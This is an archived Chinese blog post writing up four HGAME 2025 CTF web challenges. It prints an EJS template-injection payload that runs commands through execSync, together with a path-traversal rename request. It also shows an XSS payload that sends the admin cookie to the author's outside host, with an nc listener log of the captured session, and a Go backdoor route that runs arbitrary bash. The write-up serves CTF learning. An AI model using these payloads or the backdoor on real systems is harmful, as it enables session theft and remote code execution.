---
title: HGAME-2025-WEEK1-WEB CaPoωo's Blog
author: capoo
blog_name: CaPoωo's Blog
blog_url: https://capoo.me/
source_url: https://capoo.me/ctf/hgame-2025/hgame-2025-week1-web
published_at: '2027-01-02'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- JS混淆
- XSS
- 文件包含
- 栅栏密码
summary: week1-WEB Level 24 Pacman 一个黄豆吃金币游戏，利用js来实现 找到index.js 在最后有： var _score = _SCORE + 0x32 * Math.max(_LIFE - 1, 0x0);
  if (_score > 0x270f) { conso...
license: 版权归原作者所有
content_hash: sha256:9db46b6debf714f2ebb4dc7e68cf6125fd59979f2456d4e4109f79279f2919a1
---

> **原文标题**：HGAME-2025-WEEK1-WEB CaPoωo's Blog
> **作者 / 博客**：capoo（[CaPoωo's Blog](https://capoo.me/)）
> **原文链接**：<https://capoo.me/ctf/hgame-2025/hgame-2025-week1-web>
> **发布日期**：2027-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# week1-WEB

# Level 24 Pacman

一个黄豆吃金币游戏，利用js来实现
找到index.js 在最后有：

```js
var _score = _SCORE + 0x32 * Math.max(_LIFE - 1, 0x0);
if (_score > 0x270f) {
    console.log('here is your gift:aGFldTRlcGNhXzR0cmdte19yX2Ftbm1zZX0=');
} else {
    console.log('here is your gift:aGFlcGFpZW1rc3ByZXRnbXtydGNfYWVfZWZjfQ==');
}
```

0x270f 就是9999 符合题目判断

这串base64是haeu4epca_4trgm{_r_amnmse} 长得像栅栏密码，栅栏数为2 解密 hgame{u_4re_pacman_m4ster}

# Level 47 BandBomb

表面一看是个文件上传，但实际上是模板文件包含

```js
app.set('view engine', 'ejs');

const storage = multer.diskStorage({
  destination: (req, file, cb) => {
    const uploadDir = 'uploads';   //上传进来的文件会被存储到/uploads
    if (!fs.existsSync(uploadDir)) {
      fs.mkdirSync(uploadDir);
    }
    cb(null, uploadDir);
  },
  filename: (req, file, cb) => {
    cb(null, file.originalname);
  }
});

app.get('/', (req, res) => {
  const uploadsDir = path.join(__dirname, 'uploads');

  if (!fs.existsSync(uploadsDir)) {
    fs.mkdirSync(uploadsDir);
  }

  fs.readdir(uploadsDir, (err, files) => {
    if (err) {
      return res.status(500).render('mortis', { files: [] });
    }
    res.render('mortis', { files: files });  //有大问题，在这里会渲染 mortis 文件
  });
});

app.post('/upload', (req, res) => {  //文件上传点
  upload.single('file')(req, res, (err) => {
    if (err) {
      return res.status(400).json({ error: err.message });
    }
    if (!req.file) {
      return res.status(400).json({ error: '没有选择文件' });
    }
    res.json({
      message: '文件上传成功',
      filename: req.file.filename
    });
  });
});

app.post('/rename', (req, res) => {   //重命名函数，这里没有过滤文件名称，并且存在目录穿越
  const { oldName, newName } = req.body;
  const oldPath = path.join(__dirname, 'uploads', oldName);
  const newPath = path.join(__dirname, 'uploads', newName);

  if (!oldName || !newName) {
    return res.status(400).json({ error: ' ' });
  }

  fs.rename(oldPath, newPath, (err) => {
    if (err) {
      return res.status(500).json({ error: ' ' + err.message });
    }
    res.json({ message: ' ' });
  });
});

app.listen(port, () => {
  console.log(`服务器运行在 http://localhost:${port}`);
});
```

所以我们可以构造一个恶意js脚本上传，再利用刚才的重命名函数将js脚本修改

```js
<!DOCTYPE html>
<html lang="en">
<head>
</head>
<body>
      <div>
          <%= process.mainModule.require('child_process').execSync("env") %>
      </div>
</body>
</html>
```

```json
{
   "oldName":"fuck.js",
   "newName":"../views/mortis.ejs"
}
```

# Level 69 MysteryMessageBoard

一个留言板 先试着爆破一下登录

![HGAME-2025-WEEK1-WEB](./images/01.webp)

爆破出来shallot 888888

![HGAME-2025-WEEK1-WEB](./images/02.webp)

排除了SSTI与sql注入的可能，那么大概率是XSS了

后台扫描，发现存在一个/admin

![HGAME-2025-WEEK1-WEB](./images/03.webp)

其中反复提到admin来“看”，那么大概率是访问/admin 会触发XSS注入

构造远程下载admin session的payload

```js
<script>
document.write('<img src="http://capoo.me:65000/?'+document.cookie+'">');
</script>
```

![HGAME-2025-WEEK1-WEB](./images/04.webp)

本地监听获得session

```
capoo.me#+::root@KR:~# nc -lvp 65000
Listening on 0.0.0.0 65000
Connection received on 183.129.147.44 41834
GET /?session=MTc2MTczOTI2MHxEWDhFQVFMX2dBQUJFQUVRQUFBbl80QUFBUVp6ZEhKcGJtY01DZ0FJZFhObGNtNWhiV1VHYzNSeWFXNW5EQWNBQldGa2JXbHV8sKNapK2ukfokQlj19y2wuo75E3j3wUIT4c5CMLtPCWc= HTTP/1.1
Host: capoo.me:65000
Connection: keep-alive
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.6834.111 Safari/537.36
Accept: image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8
Referer: http://127.0.0.1:8888/
Accept-Encoding: gzip, deflate
```

![HGAME-2025-WEEK1-WEB](./images/05.webp)

获得flag

# Level 25 双面人派对

![HGAME-2025-WEEK1-WEB](./images/06.webp)

下载下来一个附件，IDA打开发现了UPX的痕迹，使用exeinfo pe 也能印证这一点，标准的UPX壳 直接脱壳

![HGAME-2025-WEEK1-WEB](./images/07.webp)

在wsl环境下运行这个./main 发现其一直试图向127.0.0.1:9000发送GET请求，于是打开010进行爆搜查找相关线索

![HGAME-2025-WEEK1-WEB](./images/08.webp)

![HGAME-2025-WEEK1-WEB](./images/09.webp)

```
minio:
  endpoint: "127.0.0.1:9000"
  access_key: "minio_admin"
  secret_key: "JPSQ4NOBvh2/W7hzdLyRYLDm0wNRMG48BL09yOKGpHs="
  bucket: "prodbucket"
  key: "update"
```

这是个对象存储服务的API信息，之前题目里面还有个端口，想必就是这个了
按照网上的教程配置好mc

```bash
./mc alias set fuck https://hgame.vidar.club:41126 minio_admin JPSQ4NOBvh2/W7hzdLyRYLDm0wNRMG48BL09yOKGpHs=
```

将文件下载到本地，获取源码

![HGAME-2025-WEEK1-WEB](./images/10.webp)

```go
func program(state overseer.State) {
	g := gin.Default()
	// g.StaticFS("/", gin.Dir(".", true))
	g.GET("/shell", func(c *gin.Context) {
 		cmd, _ := c.GetQuery("cmd")
 		out, err := exec.Command("bash", "-c", cmd).CombinedOutput()
 		if err != nil {
 			c.String(500, err.Error())
 			return
 		}
 		c.String(200, string(out))
 	})

	g.Run(":8080")
}
```

新增getshell路由函数，随后编译再次上传

![HGAME-2025-WEEK1-WEB](./images/11.webp)

随后就可以获取flag了

![HGAME-2025-WEEK1-WEB](./images/12.webp)
